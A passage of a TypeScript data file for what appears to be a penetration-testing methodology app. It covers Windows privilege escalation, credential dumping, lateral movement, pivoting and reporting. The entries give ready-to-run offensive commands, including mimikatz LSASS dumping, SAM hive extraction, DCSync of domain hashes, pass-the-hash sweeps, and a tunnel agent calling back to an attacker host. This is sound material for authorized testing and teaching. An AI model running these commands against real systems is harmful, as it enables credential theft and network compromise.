              'SeBackupPrivilege / SeRestorePrivilege: Enabled (Direct SAM/SYSTEM hive extraction)',
              'Local Administrators or Remote Management Users group membership',
            ],
            possibleFindings: [
              { id: 'f-se-impersonate', title: 'SeImpersonatePrivilege Present', type: 'se-impersonate' },
              { id: 'f-se-backup', title: 'SeBackupPrivilege Present', type: 'se-backup' },
            ],
            nextSteps: [
              {
                title: 'Abuse Token Privileges (Windows PrivEsc)',
                targetItemId: 'win-privesc-tokens',
                reason: 'Elevate to NT AUTHORITY\\SYSTEM immediately if privileged token is present',
              },
              {
                title: 'Enumerate Services & Unquoted Paths',
                targetItemId: 'win-privesc-services',
                reason: 'Inspect service configurations if tokens are not elevated',
              },
            ],
          },
        ],
      },
      {
        id: 'win-foot-environment',
        phaseId: 'phase-07-win-foothold',
        title: 'Environment, Network & Stored Secrets',
        description: 'Inspect internal listening sockets, established connections, ARP cache, environment variables, and PowerShell history.',
        items: [
          {
            id: 'win-foot-env-inspect',
            phaseId: 'phase-07-win-foothold',
            categoryId: 'win-foot-environment',
            title: 'Internal Network & History Triage',
            purpose: 'Discover loopback services (127.0.0.1), secondary network adapters, and cleartext passwords in PowerShell history files.',
            priority: 'medium',
            prerequisites: ['Interactive Windows shell'],
            conditions: {
              requiresShell: true,
              requiresOs: ['windows'],
            },
            tools: ['netstat', 'powershell.exe'],
            commands: [
              {
                title: 'Check Internal Listening Sockets',
                command: 'netstat -ano | findstr LISTENING',
                description: 'Identify services listening only on 127.0.0.1 not reachable from outside.',
              },
              {
                title: 'Read Console PowerShell History',
                command: 'type (Get-PSReadLineOption).HistorySavePath',
                description: 'Read commands executed by users on this host (frequently contains passwords).',
              },
              {
                title: 'Check Local Network Interfaces & Routing',
                command: 'ipconfig /all & route print',
                description: 'Detect secondary NICs for dual-homed pivoting.',
              },
            ],
            whatToLookFor: [
              'Secondary IP subnets (e.g. 172.16.x.x, 192.168.x.x)',
              'Internal web dashboards or database ports on 127.0.0.1',
              'net use or net user commands in PowerShell history with passwords',
            ],
            nextSteps: [
              {
                title: 'Windows Privilege Escalation',
                targetItemId: 'win-privesc-services',
                reason: 'Transition to system privilege escalation',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 08: WINDOWS PRIVESC
  // ==========================================================================
  {
    id: 'phase-08-win-privesc',
    number: 8,
    numberStr: '08',
    title: 'Windows PrivEsc',
    shortTitle: 'Windows PrivEsc',
    description: 'Elevate from standard unprivileged user or service account to NT AUTHORITY\\SYSTEM via token impersonation, service misconfigurations, and registry keys.',
    iconName: 'ShieldAlert',
    categories: [
      {
        id: 'win-privesc-tokens-cat',
        phaseId: 'phase-08-win-privesc',
        title: 'Token Privileges Abuse',
        description: 'Abuse SeImpersonatePrivilege, SeBackupPrivilege, SeRestorePrivilege, and SeDebugPrivilege.',
        items: [
          {
            id: 'win-privesc-tokens',
            phaseId: 'phase-08-win-privesc',
            categoryId: 'win-privesc-tokens-cat',
            title: 'SeImpersonatePrivilege (PrintSpoofer / GodPotato)',
            purpose: 'Coerce elevated authentication from named pipes or DCOM to capture NT AUTHORITY\\SYSTEM token and spawn an elevated command shell.',
            priority: 'high',
            prerequisites: ['SeImpersonatePrivilege enabled in whoami /priv'],
            conditions: {
              requiresShell: true,
              requiresOs: ['windows'],
              requiresPrivilegeLevel: ['unprivileged'],
              requiresAnyFindings: ['se-impersonate'],
            },
            playbookId: 'win-privesc',
            relationships: [
              {
                type: 'requires',
                findingType: 'se-impersonate',
                description: 'Requires SeImpersonatePrivilege finding recorded from whoami /priv',
              },
              {
                type: 'leadsTo',
                targetItemId: 'post-exploit-sam',
                description: 'Elevates to SYSTEM allowing local SAM & LSA secret dumping',
              },
              {
                type: 'triggers',
                description: 'Triggers local hash dumping and credential hunting rules',
              },
            ],
            tools: ['PrintSpoofer', 'GodPotato', 'SweetPotato'],
            commands: [
              {
                title: 'PrintSpoofer Execution (Server 2016 / 2019 / Windows 10)',
                command: '.\\PrintSpoofer64.exe -i -c "cmd.exe"',
                description: 'Spawn immediate interactive NT AUTHORITY\\SYSTEM command prompt via print spooler named pipe.',
              },
              {
                title: 'GodPotato Execution (Server 2019 / 2022 / Windows 11)',
                command: '.\\GodPotato-NET4.exe -cmd "cmd.exe /c whoami"',
                description: 'Execute command as SYSTEM via DCOM activation token theft.',
              },
            ],
            whatToLookFor: [
              'whoami returns NT AUTHORITY\\SYSTEM',
            ],
            possibleFindings: [
              { id: 'f-system-obtained', title: 'NT AUTHORITY\\SYSTEM Shell Acquired', type: 'system-access' },
            ],
            nextSteps: [
              {
                title: 'Dump Local SAM & LSA Secrets',
                targetItemId: 'post-exploit-sam',
                reason: 'Dump local credentials and hashes as SYSTEM',
              },
            ],
          },
          {
            id: 'win-privesc-sebackup',
            phaseId: 'phase-08-win-privesc',
            categoryId: 'win-privesc-tokens-cat',
            title: 'SeBackupPrivilege & SeRestorePrivilege',
            purpose: 'Bypass standard file permissions to copy sensitive registry hives (SAM, SYSTEM) or Active Directory ntds.dit directly.',
            priority: 'high',
            prerequisites: ['SeBackupPrivilege enabled'],
            conditions: {
              requiresShell: true,
              requiresOs: ['windows'],
              requiresAnyFindings: ['se-backup'],
            },
            tools: ['reg.exe', 'robocopy'],
            commands: [
              {
                title: 'Save SAM and SYSTEM Hives to Disk',
                command: 'reg save HKLM\\SAM C:\\Temp\\sam.save & reg save HKLM\\SYSTEM C:\\Temp\\system.save',
                description: 'Extract password hashes from registry using backup privileges.',
              },
            ],
            whatToLookFor: [
              'The operation completed successfully for both SAM and SYSTEM',
            ],
            nextSteps: [
              {
                title: 'Extract Local Admin Hashes with Secretsdump',
                targetItemId: 'post-exploit-sam',
                reason: 'Extract Administrator NTLM hashes offline',
              },
            ],
          },
        ],
      },
      {
        id: 'win-privesc-services-cat',
        phaseId: 'phase-08-win-privesc',
        title: 'Service & Registry Abuse',
        description: 'Unquoted service paths, weak binary permissions, modifiable service configurations, and AlwaysInstallElevated.',
        items: [
          {
            id: 'win-privesc-services',
            phaseId: 'phase-08-win-privesc',
            categoryId: 'win-privesc-services-cat',
            title: 'Unquoted Service Paths & Binary Permissions',
            purpose: 'Identify services running as LocalSystem where the executable path has spaces and no quotes, or where the executable is writable by Users.',
            priority: 'high',
            prerequisites: ['Interactive Windows shell'],
            conditions: {
              requiresShell: true,
              requiresOs: ['windows'],
            },
            tools: ['accesschk.exe', 'cmd.exe', 'powershell.exe'],
            commands: [
              {
                title: 'Query Unquoted Service Paths',
                command: 'wmic service get name,displayname,pathname,startmode |findstr /i "auto" |findstr /i /v "c:\\windows\\\\" |findstr /i /v """',
                description: 'Find auto-starting services with unquoted paths with spaces outside C:\\Windows.',
              },
              {
                title: 'Check AlwaysInstallElevated Registry Key',
                command: 'reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated',
                description: 'Check if MSI installer packages execute with elevated SYSTEM rights for standard users.',
              },
            ],
            whatToLookFor: [
              'Path: C:\\Program Files\\My App\\service.exe (spaces without quotes)',
              'AlwaysInstallElevated: 0x1 in both HKLM and HKCU (instant SYSTEM via custom MSI)',
            ],
            possibleFindings: [
              { id: 'f-always-elevated', title: 'AlwaysInstallElevated Enabled', type: 'always-install-elevated' },
            ],
            nextSteps: [
              {
                title: 'Post-Exploitation Secrets Dumping',
                targetItemId: 'post-exploit-sam',
                reason: 'Dump local credentials once SYSTEM is achieved',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 09: POST-EXPLOITATION
  // ==========================================================================
  {
    id: 'phase-09-post-exploit',
    number: 9,
    numberStr: '09',
    title: 'Post-Exploitation',
    shortTitle: 'Post-Exploit',
    description: 'Dump SAM database, LSASS process memory, LSA secrets, DPAPI keys, active user tokens, and extract cached credentials.',
    iconName: 'Skull',
    categories: [
      {
        id: 'post-exploit-sam-cat',
        phaseId: 'phase-09-post-exploit',
        title: 'Local Credentials & Hashes',
        description: 'Dump SAM database, SECURITY hive, and cached domain credentials.',
        items: [
          {
            id: 'post-exploit-sam',
            phaseId: 'phase-09-post-exploit',
            categoryId: 'post-exploit-sam-cat',
            title: 'Dump SAM & LSA Secrets',
            purpose: 'Extract local Administrator NTLM hashes and service account passwords stored in LSA secrets.',
            priority: 'high',
            prerequisites: ['Elevated administrator or SYSTEM shell'],
            conditions: {
              requiresShell: true,
              requiresPrivilegeLevel: ['system', 'root'],
            },
            tools: ['impacket-secretsdump', 'mimikatz'],
            commands: [
              {
                title: 'Remote SAM & LSA Dump with Secretsdump',
                command: "impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL",
                description: 'Extract local hashes and secrets offline from saved registry hives.',
              },
              {
                title: 'Live LSASS Dump with Mimikatz',
                command: "mimikatz.exe \"privilege::debug\" \"token::elevate\" \"sekurlsa::logonpasswords\" exit",
                description: 'Extract cleartext passwords, NTLM hashes, and Kerberos tickets from memory.',
              },
            ],
            whatToLookFor: [
              'Administrator:500:aad3b435b51404ee...:31d6cfe0d16ae931b73c59d7e0c089c0:::',
              'Plaintext passwords for active logged-in users',
            ],
            possibleFindings: [
              { id: 'f-admin-hash', title: 'Local Administrator NTLM Hash Dumped', type: 'admin-ntlm-hash' },
            ],
            nextSteps: [
              {
                title: 'Lateral Movement with Dumped Hashes',
                targetItemId: 'lateral-smb-exec',
                reason: 'Pass-the-hash to other hosts across the network',
              },
            ],
          },
        ],
      },
      {
        id: 'post-exploit-domain-secrets',
        phaseId: 'phase-09-post-exploit',
        title: 'Domain Secrets (DCSync)',
        description: 'Replicate Active Directory database secrets using Directory Replication Service Remote Protocol (MS-DRSR).',
        items: [
          {
            id: 'post-exploit-dcsync',
            phaseId: 'phase-09-post-exploit',
            categoryId: 'post-exploit-domain-secrets',
            title: 'DCSync Domain Controller Hashes',
            purpose: 'Impersonate a Domain Controller to extract all user and computer hashes (including krbtgt) from Active Directory without code execution on the DC.',
            priority: 'high',
            prerequisites: ['DS-Replication-Get-Changes and DS-Replication-Get-Changes-All permissions (Domain Admins / Enterprise Admins)'],
            conditions: {
              requiresDomainCredentials: true,
            },
            tools: ['impacket-secretsdump'],
            commands: [
              {
                title: 'DCSync Specific High-Privilege User (krbtgt)',
                command: "impacket-secretsdump -just-dc-user krbtgt '{{DOMAIN|corp.local}}/{{USERNAME}}':'{{PASSWORD}}'@{{TARGET}}",
                description: 'Extract krbtgt NT hash for Golden Ticket creation.',
              },
              {
                title: 'DCSync Entire Domain Database',
                command: "impacket-secretsdump -just-dc '{{DOMAIN|corp.local}}/{{USERNAME}}':'{{PASSWORD}}'@{{TARGET}} -outputfile domain_hashes",
                description: 'Dump all password hashes across the entire enterprise domain.',
              },
            ],
            whatToLookFor: [
              'krbtgt:502:aad3b435b51404ee...:[HASH]:::',
              'Domain Administrator password hashes',
            ],
            possibleFindings: [
              { id: 'f-krbtgt-hash', title: 'krbtgt Hash Dumped (Golden Ticket Ready)', type: 'krbtgt-hash' },
            ],
            nextSteps: [
              {
                title: 'Proceed to Objective & Proof Documentation',
                targetItemId: 'obj-proof-flags',
                reason: 'Document final root compromise proof',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 10: LATERAL MOVEMENT
  // ==========================================================================
  {
    id: 'phase-10-lateral-movement',
    number: 10,
    numberStr: '10',
    title: 'Lateral Movement',
    shortTitle: 'Lateral Movement',
    description: 'Traverse between networked hosts using Pass-The-Hash, Pass-The-Ticket, WMI, SMB, WinRM, and DCOM execution.',
    iconName: 'ArrowRightLeft',
    categories: [
      {
        id: 'lateral-execution',
        phaseId: 'phase-10-lateral-movement',
        title: 'Remote Execution & Pass-The-Hash',
        description: 'Execute code on remote domain workstations and servers using validated credentials or NTLM hashes.',
        items: [
          {
            id: 'lateral-smb-exec',
            phaseId: 'phase-10-lateral-movement',
            categoryId: 'lateral-execution',
            title: 'Pass-The-Hash Remote Execution (PsExec / WMI)',
            purpose: 'Authenticate to adjacent target systems using recovered NTLM hash without cracking plaintext password.',
            priority: 'high',
            prerequisites: ['Valid local or domain Administrator NTLM hash', 'Port 445 open on remote host'],
            conditions: {
              requiresCredentials: true,
            },
            tools: ['impacket-psexec', 'impacket-wmiexec', 'netexec'],
            commands: [
              {
                title: 'NetExec Pass-The-Hash Subnet Sweep',
                command: "nxc smb 10.10.10.0/24 -u 'Administrator' -H '{{HASH}}'",
                description: 'Sweep entire subnet to find systems sharing same local administrator hash.',
              },
              {
                title: 'Interactive Shell via WMIExec',
                command: "impacket-wmiexec -hashes :{{HASH}} Administrator@{{TARGET}}",
                description: 'Semi-interactive stealth command shell over WMI (no service binary dropped).',
              },
              {
                title: 'Interactive Shell via PsExec',
                command: "impacket-psexec -hashes :{{HASH}} Administrator@{{TARGET}}",
                description: 'Drop Windows service binary to spawn full NT AUTHORITY\\SYSTEM shell.',
              },
            ],
            whatToLookFor: [
              'Pwn3d! returned on multiple subnet machines (local admin password reuse)',
            ],
            nextSteps: [
              {
                title: 'Network Pivoting to Internal Subnets',
                targetItemId: 'pivot-socks-proxy',
                reason: 'Tunnel traffic into new internal subnets discovered on adjacent host',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 11: PIVOTING
  // ==========================================================================
  {
    id: 'phase-11-pivoting',
    number: 11,
    numberStr: '11',
    title: 'Pivoting',
    shortTitle: 'Pivoting',
    description: 'Establish SOCKS proxies, port forwarding tunnels, and routes into segregated internal networks using Ligolo-ng, Chisel, or SSH.',
    iconName: 'GitFork',
    categories: [
      {
        id: 'pivot-tunneling',
        phaseId: 'phase-11-pivoting',
        title: 'SOCKS Proxies & TUN Interfaces',
        description: 'Route attacker tools through compromised pivot host into unreachable subnets.',
        items: [
          {
            id: 'pivot-socks-proxy',
            phaseId: 'phase-11-pivoting',
            categoryId: 'pivot-tunneling',
            title: 'Ligolo-ng / Chisel TUN Pivoting',
            purpose: 'Create full TUN interface tunnel to send arbitrary Nmap scans and exploit payloads directly into internal networks.',
            priority: 'high',
            prerequisites: ['Compromised host with secondary network interface'],
            conditions: {
              requiresShell: true,
            },
            tools: ['ligolo-ng', 'chisel', 'proxychains'],
            commands: [
              {
                title: 'Start Ligolo Proxy on Attacker Machine',
                command: 'sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601',
                description: 'Attacker listener waiting for pivot agent connection.',
              },
              {
                title: 'Run Ligolo Agent on Compromised Target',
                command: '.\\agent.exe -connect {{LHOST|10.10.14.2}}:11601 -ignore-cert',
                description: 'Connect back from pivot host to attacker machine.',
              },
              {
                title: 'Add Route to Internal Subnet on Attacker Machine',
                command: 'sudo ip route add 172.16.20.0/24 dev ligolo',
                description: 'Route all traffic for internal segment directly through tunnel.',
              },
            ],
            whatToLookFor: [
              '[+] Connection received from agent',
              'Ping and nmap directly to internal 172.16.x.x IPs from attacker terminal',
            ],
            possibleFindings: [
              { id: 'f-internal-subnet-routed', title: 'Internal Subnet Pivot Established', type: 'internal-subnet-routed' },
            ],
            nextSteps: [
              {
                title: 'Re-Run Host Discovery on Internal Subnet',
                targetItemId: 'host-disc-syn-sweep',
                reason: 'Discover hosts in newly unlocked internal network segment',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 12: RE-RUN AD ENUMERATION
  // ==========================================================================
  {
    id: 'phase-12-rerun-ad',
    number: 12,
    numberStr: '12',
    title: 'Re-run AD Enumeration',
    shortTitle: 'Re-run AD',
    description: 'Re-execute BloodHound, ACL audits, and delegation analysis with newly acquired higher-privilege credentials or from newly accessed domain subnets.',
    iconName: 'RefreshCw',
    categories: [
      {
        id: 'rerun-ad-analysis',
        phaseId: 'phase-12-rerun-ad',
        title: 'Tier-0 Attack Path Verification',
        description: 'Evaluate attack graph with expanded domain permissions and session data.',
        items: [
          {
            id: 'rerun-ad-bloodhound-session',
            phaseId: 'phase-12-rerun-ad',
            categoryId: 'rerun-ad-analysis',
            title: 'BloodHound Session Collection with Privileged Account',
            purpose: 'Re-collect BloodHound graph data with a privileged user account to map active user sessions on workstations and domain controllers.',
            priority: 'high',
            prerequisites: ['New domain user or local administrator credentials obtained'],
            conditions: {
              requiresDomainCredentials: true,
            },
            repeatable: true,
            tools: ['bloodhound-python'],
            commands: [
              {
                title: 'Run BloodHound with Logged-On Session Collection',
                command: "bloodhound-python -u '{{USERNAME}}' -p '{{PASSWORD}}' -d {{DOMAIN|corp.local}} -dc {{TARGET}} -c All,LoggedOn --zip",
                description: 'Collect complete graph including active logged-on sessions.',
              },
            ],
            whatToLookFor: [
              'Domain Admin sessions on compromised workstations',
              'Unconstrained delegation servers holding Domain Admin tickets',
            ],
            nextSteps: [
              {
                title: 'DCSync Domain Hashes',
                targetItemId: 'post-exploit-dcsync',
                reason: 'Extract domain credentials to conclude attack path',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 13: OBJECTIVE
  // ==========================================================================
  {
    id: 'phase-13-objective',
    number: 13,
    numberStr: '13',
    title: 'Objective',
    shortTitle: 'Objective',
    description: 'Collect objective proof flags, capture sensitive database records, document proof of concept screenshots, and compile loot.',
    iconName: 'Trophy',
    categories: [
      {
        id: 'obj-proof',
        phaseId: 'phase-13-objective',
        title: 'Proof & Loot Collection',
        description: 'Verify and capture required engagement objectives (e.g. root.txt, user.txt, financial records, client secrets).',
        items: [
          {
            id: 'obj-proof-flags',
            phaseId: 'phase-13-objective',
            categoryId: 'obj-proof-flags',
            title: 'Capture Proof Flags & System Evidence',
            purpose: 'Record definitive proof of compromise including IP address, whoami, timestamp, and flag file contents.',
            priority: 'high',
            prerequisites: ['System or Root administrative access achieved'],
            conditions: {
              requiresPrivilegeLevel: ['root', 'system'],
            },
            tools: ['cmd.exe', 'bash'],
            commands: [
              {
                title: 'Windows Comprehensive Proof Command',
                command: 'whoami & hostname & ipconfig & type C:\\Users\\Administrator\\Desktop\\proof.txt 2>nul || type C:\\Users\\Administrator\\Desktop\\root.txt',
                description: 'Execute unified proof command to record identity, host, IP, and flag.',
              },
              {
                title: 'Linux Comprehensive Proof Command',
                command: 'id; hostname; ip a; cat /root/proof.txt 2>/dev/null || cat /root/root.txt',
                description: 'Record proof for Linux targets.',
              },
            ],
            whatToLookFor: [
              'Cryptographic proof hash / token contents',
              'Explicit whoami indicating root or nt authority\\system',
            ],
            nextSteps: [
              {
                title: 'Proceed to Engagement Reporting',
                targetItemId: 'report-attack-chain',
                reason: 'Synthesize findings and evidence into final client report',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 14: REPORTING
  // ==========================================================================
  {
    id: 'phase-14-reporting',
    number: 14,
    numberStr: '14',
    title: 'Reporting',
    shortTitle: 'Reporting',
    description: 'Document step-by-step reproducible attack paths, evidence screenshots, risk severity ratings, and actionable remediation recommendations.',
    iconName: 'FileText',
    categories: [
      {
        id: 'report-synthesis',
        phaseId: 'phase-14-reporting',
        title: 'Attack Path & Remediation',
        description: 'Synthesize the engagement narrative and provide technical guidance for risk remediation.',
        items: [
          {
            id: 'report-attack-chain',
            phaseId: 'phase-14-reporting',
            categoryId: 'report-synthesis',
            title: 'Document Complete Attack Chain Narrative',
            purpose: 'Structure an executive-ready and technically reproducible walkthrough detailing initial access, privilege escalation, and lateral movement.',
            priority: 'high',
            prerequisites: ['Proof of compromise and step logs collected'],
            tools: ['Markdown Editor', 'Report Template'],
            commands: [
              {
                title: 'Compile Engagement Notes',
                command: 'cat notes_summary.md',
                description: 'Review and organize engagement timeline and command transcripts.',
              },
            ],
            whatToLookFor: [
              'Executive Summary with clear business impact',
              'Step-by-step reproduction steps with timestamps and screenshots',
              'Remediation recommendations (e.g. enforce SMB signing, disable Print Spooler, rotate krbtgt)',
            ],
            nextSteps: [],
          },
        ],
      },
    ],
  },
];

// Helper functions for easy lookup and search
export function getAllMethodologyPhases(): MethodologyPhase[] {
  return METHODOLOGY_PHASES;
}

export function getMethodologyPhaseById(phaseId: string): MethodologyPhase | undefined {
  return METHODOLOGY_PHASES.find((p) => p.id === phaseId);
}

export function getAllMethodologyItems(): { item: import('@/types/methodology').MethodologyItem; phase: MethodologyPhase; category: import('@/types/methodology').MethodologyCategory }[] {
  const result: { item: import('@/types/methodology').MethodologyItem; phase: MethodologyPhase; category: import('@/types/methodology').MethodologyCategory }[] = [];
  for (const phase of METHODOLOGY_PHASES) {
    for (const category of phase.categories) {
      for (const item of category.items) {
        result.push({ item, phase, category });
      }
    }
  }
  return result;
}

export function getMethodologyItemById(itemId: string): { item: import('@/types/methodology').MethodologyItem; phase: MethodologyPhase; category: import('@/types/methodology').MethodologyCategory } | undefined {
  for (const phase of METHODOLOGY_PHASES) {
    for (const category of phase.categories) {
      for (const item of category.items) {
        if (item.id === itemId) {
          return { item, phase, category };
        }
      }
    }
  }
  return undefined;
}
